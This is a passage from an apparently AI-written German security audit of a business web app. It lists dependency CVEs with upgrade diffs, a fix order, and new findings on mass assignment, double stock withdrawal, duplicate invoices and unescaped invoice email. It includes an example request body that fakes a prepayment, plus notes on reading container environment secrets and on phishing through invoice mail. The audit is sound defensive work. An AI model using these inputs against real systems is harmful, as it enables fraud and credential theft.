DLL-Pfadproblem). Frontend: `npm audit --json --package-lock-only` in `frontend/`;
`package-lock.json` und `yarn.lock` stimmen bei allen relevanten Versionen überein
(beide zuletzt in `a9843fea` geändert), das Ergebnis gilt also für die `yarn.lock`, die
das Dockerfile nutzt. Erreichbarkeit per Grep über Importe und Aufrufstellen.
Netzwerk war verfügbar; Rohdaten liegen im Session-Scratchpad (`osv-backend.txt`,
`npm-audit.json`).

### D.1 Backend — zur Laufzeit erreichbar

| # | Paket (Pin) | Advisory | Fix ab | Betroffene Stelle / Einordnung |
|---|---|---|---|---|
| #49 | **starlette 0.37.2** (via fastapi 0.110.1) | CVE-2024-47874 (HIGH, Multipart-DoS), CVE-2025-54121, CVE-2026-54283 | 0.40.0 / 0.47.2 / 1.3.1 | Drei Multipart-Endpunkte: `routes/logistics.py:778,814`, `routes/invoices.py:2205`. **FastAPI 0.110 parst den Form-Body, bevor Dependencies aufgelöst werden** → Speicher-DoS ist **ohne Login** erreichbar. Blocker: fastapi 0.110.1 pinnt `starlette<0.38`, also fastapi mit anheben. **Schwere: hoch.** |
| #50 | **python-multipart 0.0.20** | CVE-2026-42561 (HIGH, unbegrenzte Part-Header), CVE-2026-40347 (Preamble-DoS), CVE-2026-53537 | 0.0.31 | Dieselben drei Endpunkte, ebenfalls vor Auth. **Schwere: hoch.** |
| #51 | **weasyprint 66.0** | CVE-2025-68616 (HIGH, SSRF via Redirect), CVE-2026-49452 (CSS-Injection, noch ohne Fix) | 68.0 / — | `pdf_service.py:1511,1516`, `logistics.py:200,1105`, `einvoice_generator.py:339` mit Default-`url_fetcher`. Erreichbar für jeden Mitarbeiter über #5 (Kundenname), für Admins zusätzlich über `logo_data`/`logo_url` in `pdf_service.py:405-408` und `templates/purchase_order.py:50-51` (`PUT /company-settings` ist Admin-only, `settings.py:48`). Das Upgrade schließt nur die Redirect-Variante; der eigentliche Fix ist #5. **Schwere: hoch, deckt sich mit #5.** |
| #52 | **pillow 11.3.0** (transitiv über weasyprint) | 19 CVEs, u. a. CVE-2026-25990 (PSD OOB-Write), CVE-2026-59199/59197 (Heap-OOB), CVE-2026-40192 (FITS-Bombe) | 12.3.0 | Nicht direkt importiert, aber WeasyPrint dekodiert jedes `<img>` mit Pillow. Über #5 kontrolliert ein Mitarbeiter (oder der Host hinter einer Logo-URL) die Bildbytes → Speicherkorruption erreichbar. **Schwere: hoch, solange #5 offen ist; danach mittel.** |
| #53 | **PyJWT 2.10.1** | CVE-2026-32597 (HIGH, `crit`-Header nicht geprüft) | 2.12.0 (→ 2.13.0) | `helpers/auth.py:61`. HS256 mit Server-Secret, Fälschung braucht weiter das Secret. JWK/JWKS-CVEs (48522-48526) unerreichbar (kein `PyJWKClient`). **Schwere: niedrig.** |
| #54 | **pymongo 4.5.0** (via motor 3.3.1) | CVE-2024-5629 (MODERATE, BSON-OOB-Read) | 4.6.3 | Jeder DB-Read; Exploit braucht eine kompromittierte MongoDB. motor 3.3.1 erlaubt `pymongo<5` → auf aktuelles 4.x heben ohne motor anzufassen. **Schwere: niedrig.** |
| #55 | **lxml 6.0.1** | CVE-2026-41066 (HIGH, XXE in `iterparse`) | 6.1.0 | Praktisch unerreichbar: nur `fromstring` auf selbst erzeugte RDF/XMP-Strings (`einvoice_generator.py:520-521`), kein Fremd-XML. Trotzdem heben. **Schwere: niedrig.** |
| #56 | **urllib3 2.5.0 / requests 2.32.5** | CVE-2025-66471/66418, CVE-2026-21441/44431, CVE-2026-25645 | 2.7.0 / 2.33.0 | Einziger Laufzeit-Nutzer ist `resend` → nur ausgehend zu api.resend.com. Braucht bösartigen Server oder Proxy. **Schwere: niedrig.** |

**Fix #49–#56** (ein Commit, danach `pytest` + PDF-Erzeugung manuell prüfen):

```diff
--- a/backend/requirements.txt
+++ b/backend/requirements.txt
-fastapi==0.110.1
-starlette==0.37.2
-python-multipart==0.0.20
-weasyprint==66.0
-pillow==11.3.0
-PyJWT==2.10.1
-pymongo==4.5.0
-lxml==6.0.1
-urllib3==2.5.0
-requests==2.32.5
+fastapi==<aktuell>          # zieht starlette>=1.3.1
+python-multipart==0.0.31
+weasyprint==68.0
+pillow==12.3.0
+PyJWT==2.13.0
+pymongo==<aktuelles 4.x>
+lxml==6.1.0
+urllib3==2.7.0
+requests==2.33.0
```

FastAPI 0.110 → aktuell ist ein größerer Sprung (Pydantic-v2-Details, `on_event` →
`lifespan`, `response_model`-Verhalten bei `None`). Vorher die ~90 Integrationstests
gegen die neue Version laufen lassen. **Aufwand: M.**

### D.2 Backend — installiert, aber ungenutzt (im Produktions-Image, da das Dockerfile die ganze `requirements.txt` installiert)

| # | Paket | Befund |
|---|---|---|
| #57 (niedrig) | `python-jose 3.5.0`, `passlib 1.7.4` | **Nirgends importiert** (Auth nutzt `bcrypt` + `PyJWT` direkt). Ziehen `ecdsa 0.19.1` (CVE-2024-23342 Minerva, **kein Fix**; CVE-2026-33936), `pyasn1 0.6.1` (5 DoS-CVEs), `rsa` mit. → entfernen. |
| | `cryptography 45.0.7` (9 CVEs), `zeep 4.3.2` (CVE-2026-58501), `boto3/botocore/s3transfer`, `pandas/numpy`, `PyPDF2 3.0.1` (CVE-2023-36464, nur Tests), `reportlab`, `qrcode`, `typer/rich/shellingham`, `xmlschema/elementpath`, `oauthlib/requests-oauthlib`, `jq`, `schedule`, `s5cmd`, `xmltodict` | Zur Laufzeit ungenutzt → entfernen; kleineres Image, weniger Scanner-Treffer. `reportlab`/`qrcode` sind laut CLAUDE.md §2 noch gelistet, im Code aber ohne Import — vor dem Entfernen `grep -r "reportlab\|qrcode" backend/` wiederholen. |
| | `black 25.1.0` (CVE-2026-32274), `pytest 8.4.2` (CVE-2025-71176), `Pygments`, `click 8.2.1` (CVE-2026-7246, `click.edit` ungenutzt), `flake8/mypy/isort` | Dev-Tooling im Prod-Image → `requirements-dev.txt`. |
| | `Brotli 1.1.0`, `fonttools 4.59.2`, `idna 3.10`, `python-dotenv 1.1.1` (CVE-2026-28684 nur `set_key`) | Transitiv, keine Angriffsfläche im Code. |

Sauber laut osv.dev: fastapi 0.110.1 selbst, uvicorn 0.25.0, h11 0.16.0, httpx 0.27.2,
pydantic 2.11.7, bcrypt 4.3.0, motor 3.3.1, resend 2.19.0, anyio 4.10.0.

**Aufwand #57:** S (Liste kürzen) + Testlauf.

### D.3 Frontend — `npm audit`: 38 Advisories (17 high, 10 moderate, 11 low, 0 critical) — **alle Build-/Dev-Zeit, nichts davon im Browser-Bundle**

- **Laufzeit-Bundle ist sauber:** axios 1.19.0, dompurify 3.4.13, react-router(-dom)
  7.18.2, lodash 4.18.1, react/react-dom 19.2.8, follow-redirects 1.16.0, form-data
  4.0.6, sonner 2.0.7 — null Treffer auf osv.dev.
- Alle Funde hängen unter **react-scripts 5.0.1** (CRA, unmaintained; npm schlägt als
  „Fix" `react-scripts@0.0.0` vor, also keinen): `webpack-dev-server 4.15.2` (6 GHSAs,
  nur Dev-Server), verschachteltes `postcss 7.0.39` unter `resolve-url-loader` (5 GHSAs;
  Root-postcss ist 8.5.25), `svgo 1.3.2` + `nth-check 1.0.2` (Build), `serialize-javascript`
  (terser/workbox, Build), `nanoid`, `fast-uri`, `js-yaml`, `bfj/jsonpath/underscore`,
  `express/body-parser/qs`, `sockjs/uuid`, `@eslint/plugin-kit` (Fix: eslint 9.39.5), `colord`.
- **#58 | niedrig | Abhängigkeiten (Frontend-Toolchain):** Realistische Abhilfe ist die
  Migration von CRA/CRACO auf **Vite** (Aufwand M); kurzfristig `eslint` auf 9.39.5 heben
  (räumt die zwei direkten Low-Findings). Kein akuter Handlungsbedarf für die Laufzeit.

### D.4 Container-Images (`backend/Dockerfile`, `frontend/Dockerfile`, Compose)

| # | Image | Befund |
|---|---|---|
| #59 (niedrig) | `node:20-alpine` (Build-Stage) | **Node 20 ist seit 2026-04-30 EOL** → `node:22-alpine`. Nicht im Laufzeit-Image. |
| | `python:3.11-slim` | Floating Tag, kein Digest; Python 3.11 bis 2027-10 unterstützt. OK. |
| | `nginx:alpine` | Floating Tag, Laufzeit-Image; ohne `--pull` beim Build bleibt ein alter lokaler Cache alt. |
| | `mongo:7.0` | MongoDB 7.0 am Ende des Support-Fensters (Aug 2026) → 8.0 einplanen. |
| | `caddy:2-alpine` | Floating Tag. |

Keines der fünf Images ist auf einen Digest gepinnt. Empfehlung: `docker compose build
--pull` in `deploy/README-Server.md` aufnehmen; Digest-Pins optional (Reproduzierbarkeit
vs. automatische Sicherheitsupdates — für einen kleinen Betrieb sind Floating-Tags mit
`--pull` das bessere Verhältnis).

**Aufwand #59:** S.

---

## E) Zu prüfen — Annahmen

Diese Punkte konnte ich aus dem Code nicht sicher belegen:

1. **Uvicorn-Access-Log tatsächlich aktiv** — aus dem Dockerfile-CMD geschlossen (kein
   `--no-access-log`); nicht am laufenden Container geprüft. Gegenprobe:
   `docker logs wawi_backend | grep 'token='`.
2. **`/proc/self/environ` im Container lesbar** — Standard-Docker: ja, gleicher User.
   Ob `backend/.env` im Image liegt, hängt von `.dockerignore` ab; `environ` reicht ohnehin.
3. **Resend und `\r\n` im Betreff** — Header-Injection auf SMTP-Ebene nicht testbar ohne echten Versand.
4. **ReDoS-Wirkung in MongoDB 7** — PCRE2 mit Match-Limits; nicht gemessen.
5. **Welche Compose-Datei auf dem öffentlichen Server läuft** — laut Antwort „Dev-Stack";
   wenn das `docker-compose.yml` ist, gilt #21 als kritisch.
6. **Ob das alte JWT-Secret aus der Historie irgendwo läuft** — Betreiber weiß es nicht;
   Rotation ist so oder so nötig.
7. **`perform_lager_pick`-Insert nach Teilentnahme** — bricht `insert_one` ab, sind die
   Quell-Lose schon reduziert (Warenverlust ohne Ziel-Item). Aus dem Code logisch, nicht reproduziert.
8. **`customer-files/{id}/copy`** — ob ein Mitarbeiter Dateien in fremde Kundenablagen
   kopieren kann, nicht geprüft.
9. **`process_scheduled_sends`** flippt alle offenen Positionen einer Frachtgruppe, auch
   nicht fällige (`logistics_service.py:629-633`) — vermutlich gewollt, nicht dokumentiert.
10. **AV-Verträge** mit Resend und Make.com — außerhalb des Codes.

---

## F) Nicht ausreichend geprüft

- **Laufzeitverhalten**: kein Test gegen ein laufendes System; alle Race Conditions und
  DoS-Aussagen sind aus dem Code abgeleitet, nicht reproduziert.
- **Frontend-Logik in der Breite**: ~150 Komponenten; geprüft wurden Auth, XSS-Senken,
  Downloads, Mail-Modale, Uploads und die leeren `catch`-Blöcke, nicht jede Seite.
- **Produktionsplan, Musterlager, Provisionen, Mahnwesen** fachlich nur oberflächlich
  (Autorisierung ja, Geschäftslogik nein).
- **`template_renderer` / Template-Bedingungen**: Escaping geprüft, Spiegelung
  Frontend↔Backend (CLAUDE.md §5.1) nicht verglichen.
- **Make.com-Szenarien selbst**: was dort mit den Daten passiert, liegt außerhalb des Repos.
- **Git-Historie über `backend/.env` hinaus**: nur nach `.env`, Resend-Mustern und
  Webhook-URLs gesucht; ältere Branches (`main-emergent`) nicht Datei für Datei durchsucht.
- **Node-Toolchain (CRA/react-scripts)**: Build-time-Abhängigkeiten nur per Audit-Tool, nicht manuell.

---

## G) Empfohlene Reihenfolge

**Sofort, bevor irgendetwas anderes passiert (alles S):**

1. **#2** Resend-Key rotieren, JWT-Secret neu setzen, Make.com-Webhooks neu erzeugen.
2. **#1** Registrierung hinter Admin, Rollen-Dropdown raus, Erst-Admin-Skript.
3. **#21** Prüfen, welche Compose-Datei öffentlich läuft; ggf. sofort auf Server-Stack.
4. **#19** PostHog entfernen, Badge-Remover entfernen.
5. **#9** `--no-access-log`, Logs auf dem Server einmal leeren (`docker compose … logs` rotieren).

**Quick Wins (S, je ein Commit):**

6. **#3 (Kern)** `is_active` prüfen, `require_admin`/`require_permission`, Passwort-Änderung.
7. **#23** Rate-Limit + Dummy-Hash + Mindestlänge.
8. **#8** Upload-Whitelist + Größe + PDF-only-Vorschau.
9. **#10** Destruktive Endpunkte an Berechtigungen hängen.
10. **#12**, **#14**, **#15**, **#16** Status-Guards, Wareneingang, Sammelbelege, Mail-Fehler als 502.
11. **#24**, **#25**, **#27**, **#28**, **#29**, **#40**, **#44** Konfiguration und Härtung.
12. **#22**, **#30**, **#36**, **#38** Admin-Schutz, Ordner, 401-Interceptor, Lost Update.
13. **#57**, **#59** Ungenutzte Pakete raus, `node:22-alpine`.

**Mittlere Umbauten (M):**

14. **#5** `url_fetcher` + Escaping in allen PDF-Templates (entschärft zugleich #51, #52).
15. **#49–#56** Abhängigkeiten heben, insbesondere fastapi/starlette/python-multipart (Multipart-DoS ohne Login).
16. **#4** + **#26** Pydantic-Modelle für alle `dict`-Bodies (schließt Mass Assignment und Operator-Injection gemeinsam).
17. **#11** Geschäftsregeln typisiert und Admin-only.
18. **#7** Mail-Empfänger an Belege binden. ✔ 2026-09-10
19. **#9** Download-Tokens statt Vollzugriffs-JWT in der URL.
20. **#13**, **#17**, **#31**, **#32**, **#33** Rechnungs-Statusautomat und Beträge.
21. **#20**, **#41** Pagination.
22. **#34**, **#35**, **#37** PDF-Reste, Denormalisierung, Backups.

**Große Umbauten (L):**

23. **#3 (Breite)** alle 306 Routen mit Berechtigungen versehen.
24. **#6** Transaktionen (Replica-Set) oder atomare Updates in allen Bestandspfaden.
25. **#18** + **#39** Lösch-/Anonymisierungs- und Auskunftskonzept. ✔ 2026-09-10
26. **#2 (Historie)** ✔ 2026-09-10 — und deutlich kleiner als hier angenommen: die `.env` lag allein in `main-emergent`. Kein `filter-repo`, kein Force-Push, keine Klone betroffen; der Branch ist gelöscht.
27. **#58** CRA → Vite (optional, räumt die Build-Toolchain auf).

Nach Freigabe eines Befunds („fix #7") setze ich ihn als eigenen Commit um, mit Test,
wo sinnvoll, und beschreibe, was sich am Verhalten ändert und was manuell zu prüfen ist.

---
---

# Zweiter Durchgang — 2026-09-16

Stand: 2026-09-16 · Branch `claude/security-audit-web-app-2c5c93` · Commit-Basis `14b693ff`
Reviewer: Claude (Senior-Review + Security-Audit), **kein Code geändert**.

## Auftrag und Abgrenzung

Dieser Durchgang prüft zweierlei: ob die 48 Fixes aus dem ersten Durchgang halten,
was die Statustabelle oben behauptet, und was seither oder damals unentdeckt blieb.
Die Nummerierung läuft bei **#60** weiter; die Befunde #1–#59 bleiben unverändert
stehen.

**Betriebskontext** (Angabe des Betreibers, 2026-09-16): Der Linux-Server läuft
weiterhin als **Demo unter öffentlicher Domain mit Mock-Daten**. Nutzer sind
Mitarbeiter der Kundenfirma, Konten legt allein der Administrator an. Resend-Key
und Make.com-Webhooks sind auf dem Server gesetzt.

## Methodik

Statische Analyse durch sieben parallele Prüfläufe (Auth/Rechte, Eingabevalidierung,
Uploads/PDF/SSRF, E-Mail, Frontend, Deployment, Datenschutz, Korrektheit), jeder
Befund von mir an der Fundstelle gegengelesen. Dazu **dynamische Stichproben** gegen
den lokalen Docker-Stack (`business_central_backend`, Mock-Datenbank): ein eigens
angelegtes Mitarbeiterkonto mit genau einem Recht, Sonden gegen 15 Endpunkte,
danach wieder gelöscht. Abhängigkeiten gegen die OSV-Datenbank geprüft
(96 Backend-Pins, Frontend-Lockfile). Kein Exploit, kein `send-email`-Aufruf
(Resend verschickt echt), keine Änderung am Server.

Schwere-Skala und Aufwandsangaben wie im ersten Durchgang.

---

## Was aus dem ersten Durchgang hält

Gegengeprüft, mit Fundstelle. Diese Punkte sind **bestätigt in Ordnung**:

| Fix | Nachweis |
|---|---|
| #1 Registrierung | `routes/auth.py:36-50` Admin-Gate; Mindestlänge 12 an **allen drei** Passwortwegen (`:52`, `:206`, `:232`); erster Admin nur über `scripts/create_admin.py` mit `getpass` |
| #3 Rechte | Router-Wächter greift; **empirisch belegt**: Mitarbeiter mit nur `can_view_sales` bekommt 403 auf Kunden, Rechnungen, Lieferanten, Pickliste, Produkt-Templates, Nutzerliste, Datenbank-Reset, alle drei Sammellöschungen, Schreiben im eigenen Modul und fremde Auskunft. `_template_path` liest `scope["route"]`, das Starlette **vor** der Dependency-Auflösung setzt — der Fallback ist zur Laufzeit unerreichbar |
| #3 `is_active` | An beiden Stellen geprüft (`helpers/auth.py:125`, `auth.py:141`); pseudonymisierte Konten kommen nicht mehr hinein |
| #5 WeasyPrint | Alle fünf `HTML(`-Aufrufe im Produktivcode tragen `url_fetcher=restricted_url_fetcher`; nur `data:` passiert (`services/pdf_security.py:41-49`) |
| #6 Lagerentnahme | `_consume_from_lot` mit `$gte`-Filter und `$inc` in einer Operation, drei Wiederholungen (`logistics_service.py:846-899`) |
| #8 Uploads | Dateiname ist server-erzeugte UUID, Client-Name landet nie im Pfad; kein `StaticFiles`-Mount; Vorschau nur PDF |
| #9 Download-Token | 120 s, pfadgebunden, Anmelde-Token als Query wird abgelehnt und umgekehrt |
| #15 Sammelbelege | Bedingte Reservierung je Quelle mit Rücknahme (`helpers/merging.py:39-88`) |
| #22 Letzter Admin | Herabstufen, Deaktivieren, Löschen und Selbstlöschung geprüft; `PATCH /users/me` lässt nur Vor- und Nachname durch |
| #23 Brute Force | Sliding Window je Konto und IP auf `time.monotonic`, Dummy-Hash gegen das Zeitorakel |
| #25 Header | Der Caddy-Block wirkt auch auf `/api`-Antworten: er enthält mit `-Server` eine Löschung, dadurch werden alle Operationen des Blocks beim Schreiben der Antwort ausgeführt |
| #26/#27 | `as_id()` an den sechs gemeldeten Stellen; jedes `$regex` im Laufzeitcode escaped und längenbegrenzt |
| #32 | Storno und Schlussrechnung markieren erst bedingt, fügen dann ein, nehmen bei Fehler zurück |
| #37 Backup | `set -euo pipefail`, `server.env` wird **gelesen statt gesourct**, Passphrase über Datei statt Argument, `gpg --symmetric --cipher-algo AES256`, Gegenlesen, `chmod 600`, kein `StrictHostKeyChecking=no` |
| #40/#5.3 Nummernkreis | `_next_counter` atomar, Unique-Index ist Startbedingung — **mit einer Ausnahme, siehe #66** |
| #44 Worker | Referenz liegt in `app.state` |
| #19 Tracking | Kein PostHog, kein Google Fonts, kein CDN; das gebaute Frontend kontaktiert zur Laufzeit ausschließlich den eigenen Origin |
| #21 Ports | Dev-Stack auf `127.0.0.1`, Server-Stack ohne Mongo- und Backend-Port |
| #24 CORS | Aus `CORS_ORIGINS`, `allow_credentials=False`, Methoden und Header eingeschränkt |
| #58 Frontend-Laufzeit | `axios 1.19.0`, `dompurify 3.4.13`, `react-router 7.18.2` — **keine** offenen Treffer in OSV. Die 36 npm-Findings hängen alle in der Build-Kette von `react-scripts` |
| Passworthash | `User` kennt `password_hash` nicht; kein Endpunkt gibt ihn heraus (Pydantic-Default `extra='ignore'`) |
| JWT | `algorithms=[HS256]` erzwungen, `sub` wird von PyJWT 2.10 als String validiert |
| Empfängerregel (#7) | Domainvergleich ist exakte Mengenzugehörigkeit, **kein** `endswith`; Freemail öffnet keine Nachbarschaft; alle sechs Versender prüfen vor dem Versand und protokollieren nach dem Erfolg |
| Druckdaten-Auswahl | `selected_file_ids` wird gegen die Belegkette geschnitten — eine fremde Datei-ID fällt weg, IDOR ausgeschlossen |

---

## Befunde des zweiten Durchgangs

Sortiert nach Schwere. Jeder Befund trägt seine Kategorie: **K** = Korrektheit,
**S** = Sicherheit, **D** = Datenschutz.

### #60 | hoch | S — Mass Assignment: fingierte Vorauszahlung | `backend/routes/helpers/updates.py:59-70`, `backend/routes/invoices.py:1720`

**Problem:** `INVOICE_GESPERRT` sperrt `vorkasse_invoice_id`, `is_final_invoice`,
`final_amount` und `vorkasse_difference` — **nicht** `is_vorkasse` und
`vorkasse_amount`. Beide sind Modellfelder (`models/invoice.py:190-191`) und damit
über `PUT /invoices/{id}` frei setzbar. `create-final-invoice` liest daraus die
bereits geleistete Zahlung:

```python
vorkasse_amount = vorkasse_invoice.get("vorkasse_amount") or vorkasse_invoice.get("paid_amount") or 0
```

Der eigentliche Weg `mark-vorkasse` validiert den Betrag sorgfältig (Typ, kein
`bool`, nicht negativ, Deckung des Belegs, `assert_aenderbar`) — der PUT-Weg
umgeht jede dieser Prüfungen.

**Risiko:** Ein Mitarbeiter mit `can_edit_accounting` setzt auf einer
Entwurfsrechnung `{"is_vorkasse": true, "vorkasse_amount": 5000}` und erzeugt
danach die Schlussrechnung. Die trägt eine Zahlung über 5.000 EUR, die nie
eingegangen ist, fällt aus dem Mahnwesen und geht so in den DATEV-Export.
Umgekehrt hebt `is_vorkasse: false` die Sperre „bereits als Vorkasse vermerkt" auf.

**Fix:**

```diff
 INVOICE_GESPERRT = GEMEINSAM_GESPERRT | {
     "paid_date", "paid_amount", "skonto_applied", "skonto_amount",
     "payments", "applied_credit_note_ids",
-    "vorkasse_invoice_id", "vorkasse_invoice_number",
+    "is_vorkasse", "vorkasse_amount",
+    "vorkasse_invoice_id", "vorkasse_invoice_number",
     "is_final_invoice", "final_amount", "vorkasse_difference",
```

Dazu ein Fall in `tests/test_invoice_status_guards.py`.

**Aufwand:** S

---

### #61 | hoch | K — Datenverlust im Normalbetrieb: Bestell-PUT streift die Lagerfelder ab | `backend/models/purchase.py:227`, `backend/routes/purchase.py:696`

**Problem:** `PurchaseOrderUpdate.items` ist als `Optional[List[QuoteItem]]`
typisiert. `QuoteItem` kennt `received_quantity`, `sent_to_logistics`,
`sample_quantity`, `delivered_quantity`, `ready_for_incoming` und
`quote_position_number` nicht — diese Felder stehen in **keinem** Modell, sie
entstehen nur dynamisch im Wareneingang. Pydantic v2 verwirft Unbekanntes
(Default `extra='ignore'`), und der Endpunkt ersetzt danach das ganze Array:

```python
update_data["items"] = [item.dict() if hasattr(item, 'dict') else item for item in order_update.items]
```

Der Lese-Endpunkt hat kein `response_model`, liefert die Felder also aus; die
Oberfläche schickt sie beim Speichern zurück, und das Casting löscht sie.
Auslöser ist kein Angriff, sondern ein normaler Klick:
`PurchaseOrderDetailPage.js:478` und `:501` senden beim Schmücken einer Position
`{ ...order, items: updatedItems }`.

**Risiko:** Ist-Menge, Mustermenge und das Logistik-Kennzeichen einer bereits
erfassten Bestellposition verschwinden stillschweigend. Der Riegel aus #14 ist
damit weg (die Position gilt wieder als nicht gesendet; der zweite Riegel über
das vorhandene Packing-Item hält noch), zurückbehaltene Muster gehen beim
nächsten Versand mit, und ohne `quote_position_number` zieht
`resolve_confirmation_items` die falsche Angebotsposition.

**Fix:** Serverseitige Positionsfelder nie vom Client übernehmen.

```diff
+PO_ITEM_BESTAND = ("received_quantity", "sent_to_logistics", "sample_quantity",
+                   "delivered_quantity", "ready_for_incoming", "deviation_email_sent",
+                   "deliveries", "quote_position_number")
+
     if order_update.items is not None:
-        update_data["items"] = [item.dict() if hasattr(item, 'dict') else item for item in order_update.items]
+        alt = {i.get("id"): i for i in (existing.get("items") or [])}
+        neu = []
+        for item in order_update.items:
+            d = item.dict() if hasattr(item, "dict") else dict(item)
+            vorher = alt.get(d.get("id"), {})
+            d.update({k: vorher[k] for k in PO_ITEM_BESTAND if k in vorher})
+            neu.append(d)
+        update_data["items"] = neu
```

Test: Position mit Ist-Menge erfassen, danach die Bestellung per PUT speichern,
Ist-Menge muss stehen bleiben.

**Aufwand:** S

---

### #62 | hoch | K+S — Doppelte Lagerentnahme über die Auftragsbestätigung | `backend/routes/sales.py:1350-1385`, `:1525`

**Problem:** `filter_update` ist eine Whitelist auf **oberster Ebene**. `items`
steht darauf und geht als rohe Liste ins `$set`, ohne Prüfung der einzelnen
Positionsfelder. An der Auftragsbestätigung sind damit `picked_quantity` und
`stock_picks` frei setzbar — genau die Felder, aus denen `pick-stock` die noch
offene Menge rechnet (`open_qty = quantity - picked_quantity`).

**Risiko:** Zweierlei. Erstens absichtlich: `picked_quantity` auf 0 setzen, dann
entnimmt `pick-stock` dieselbe Lagerware ein zweites Mal — eine echte
Bestandsbewegung per FIFO, die sich nur über „Menge korrigieren" heilen lässt.
Zweitens unabsichtlich: Die Detailseite schickt beim Ändern einer Position das
ganze Objekt zurück (`OrderConfirmationDetailPage.js:238`); läuft parallel eine
Auslagerung, überschreibt das absolute `$set` den per `$inc` fortgeschriebenen
Stand und hebelt Fix #6 aus.

**Fix:** Positionen zusammenführen statt ersetzen, serverseitige Felder aus dem
Bestand übernehmen.

```diff
+CONFIRMATION_ITEM_GESPERRT = frozenset({"picked_quantity", "stock_picks"})
+
+def merge_items(neu: list, alt: list, gesperrt) -> list:
+    """Positionen per `id` zusammenfuehren; gesperrte Felder kommen aus dem Bestand."""
+    alt_by_id = {i.get("id"): i for i in (alt or []) if isinstance(i, dict)}
+    out = []
+    for it in neu or []:
+        if not isinstance(it, dict):
+            raise HTTPException(422, "items: Position muss ein Objekt sein")
+        vorher = alt_by_id.get(it.get("id"), {})
+        out.append({**it, **{k: vorher[k] for k in gesperrt if k in vorher}})
+    return out
```

```diff
     confirmation_data = filter_update(confirmation_data, OrderConfirmation, CONFIRMATION_GESPERRT)
+    if "items" in confirmation_data:
+        confirmation_data["items"] = merge_items(
+            confirmation_data["items"], existing.get("items"), CONFIRMATION_ITEM_GESPERRT)
```

**Aufwand:** M

---

### #63 | hoch | K — Zweite Ausgangsrechnung über denselben Warenausgang | `backend/routes/warehouse.py:1248-1300`

**Problem:** `PUT /warehouse/outgoing/update-status` prüft nur, ob der neue Wert
in `OUTGOING_STATUS_FLOW` steht — **nicht die Richtung** und **nicht**, ob die
Fracht schon eine Rechnung trägt. Der Statuswechsel wird unbedingt geschrieben,
und bei `picked_up` läuft `_auto_create_outgoing_invoice` jedes Mal erneut;
`freight.invoice_id` wird nur gesetzt, nie gelesen.

**Risiko:** `picked_up` → zurück auf `ready` → `picked_up` ergibt zwei
Ausgangsrechnungen mit eigener AR-Nummer über dieselbe Ware, beide im Mahnwesen
und beide im DATEV-Export. Dasselbe bei einem Doppelklick: die Oberfläche
sperrt den Knopf erst nach dem Absenden.

**Fix:** Rechnung nur einmal, und nur beim Vorwärtsschritt.

```diff
+    if OUTGOING_STATUS_FLOW.index(new_status) <= OUTGOING_STATUS_FLOW.index(current_status):
+        raise HTTPException(status_code=409,
+                            detail=f"Von '{current_status}' geht es nicht zurueck auf '{new_status}'")
...
-    if new_status == "picked_up":
+    if new_status == "picked_up" and not freight.get("invoice_id"):
```

Sauberer noch: die Fracht vor der Rechnungsanlage bedingt markieren
(`update_one({"id": …, "invoice_id": {"$in": [None, ""]}}, …)`) und nur bei
`modified_count == 1` erzeugen.

**Aufwand:** S

---

### #64 | hoch | K — Frachtanmeldung ohne Statusfilter: doppelter Versand, doppelter Lieferschein | `backend/routes/logistics.py:742-775`

**Problem:** Zwei Fehler in derselben Funktion.

```python
await db.packing_items.update_many({"id": {"$in": data.packing_item_ids}},
                                   {"$set": {"status": "versendet", ...}})
delivery_note_id = await _auto_create_delivery_note(...)
await db.registered_freight.insert_one(freight.dict())
```

Erstens fehlt `"status": {"$ne": "versendet"}` im Filter — dieselben Positionen
lassen sich in eine zweite Fracht packen. Zweitens stehen die Positionen **vor**
dem Einfügen der Fracht auf `versendet`: scheitert der Insert, sind sie aus der
Pickliste verschwunden, ohne dass es eine Fracht gibt.

**Risiko:** Zweiter Lieferschein über dieselbe Ware, zusammen mit #63 auch eine
zweite Rechnung. Im Fehlerfall Ware, die im System als versendet gilt, aber
nirgends angemeldet ist.

**Fix:**

```diff
     if data.packing_item_ids:
-        await db.packing_items.update_many(
-            {"id": {"$in": data.packing_item_ids}},
+        res = await db.packing_items.update_many(
+            {"id": {"$in": data.packing_item_ids}, "status": {"$ne": "versendet"}},
             {"$set": {"status": "versendet", ...}})
+        if res.matched_count != len(set(data.packing_item_ids)):
+            raise HTTPException(status_code=409,
+                                detail="Mindestens eine Position ist bereits versendet")
```

und die Fracht zuerst einfügen, danach die Positionen umstellen.

**Aufwand:** S

---

### #65 | hoch | S — Rechnungs-E-Mail: Freitext und Kundenname roh im HTML | `backend/routes/invoices.py:2397, 2408-2419`

**Problem:** Angebot, Auftragsbestätigung, Bestellung und Einkaufsanfrage führen
den Freitext des Versanddialogs durch `clean_text_block`. Die Rechnung nicht:

```python
message = email_data.get("message", "")
...
<p>Sehr geehrte Damen und Herren{f', {customer_name}' if customer_name else ''},</p>
{f'<p>{message}</p>' if message else '<p>anbei erhalten Sie unsere Rechnung.</p>'}
```

Der Docstring von `utils/mail_guard.py` behauptet, der Freitext werde bei allen
Versendern escaped. Für diesen einen stimmt das nicht.

**Risiko:** Ein Mitarbeiter mit `can_edit_accounting` verschickt beliebiges
Markup — Links, Bilder, Layout — mit Firmenabsender, Firmenbriefkopf und einer
**echten Rechnung samt ZUGFeRD-XML im Anhang**. Das ist die glaubwürdigste
Phishing-Mail, die dieses System erzeugen kann. Die Empfängerregel aus #7
begrenzt das auf Kundenadressen und deren Domain, hebt es aber nicht auf.

**Fix:**

```diff
+from utils.mail_guard import clean_text_block
-    message = email_data.get("message", "")
+    message = clean_text_block(email_data.get("message"))
...
-        customer_name = customer_data.get("company_name") or customer_data.get("company") or ...
+        customer_name = html.escape(customer_data.get("company_name")
+                                    or customer_data.get("company") or ...)
```

Dazu ein Sucher-Test analog `tests/test_versandprotokoll.py`, der jeden
Versender auf `clean_text_block` prüft.

**Aufwand:** S

---

### #66 | hoch | K — Lieferscheinnummer aus „höchste + 1" | `backend/services/logistics_service.py:674-690`

**Problem:** Genau das Muster, das CLAUDE.md §5.3 verbietet und das #40 für alle
anderen Belegarten abgeschafft hat — nur der Lieferschein zieht seine Nummer
weiterhin aus dem Bestand:

```python
last = await db.delivery_notes.find({"delivery_note_number": {"$regex": ...}}) \
    .sort("delivery_note_number", -1).limit(1).to_list(1)
...
return _format_number(prefix, ..., last_num + 1)
```

**Risiko:** Zwei gleichzeitige Frachtanmeldungen bekommen dieselbe
Lieferscheinnummer. Nach dem Löschen eines Lieferscheins wird seine Nummer erneut
vergeben. Beides ist in einer Buchhaltung nicht reparierbar, und beides ist der
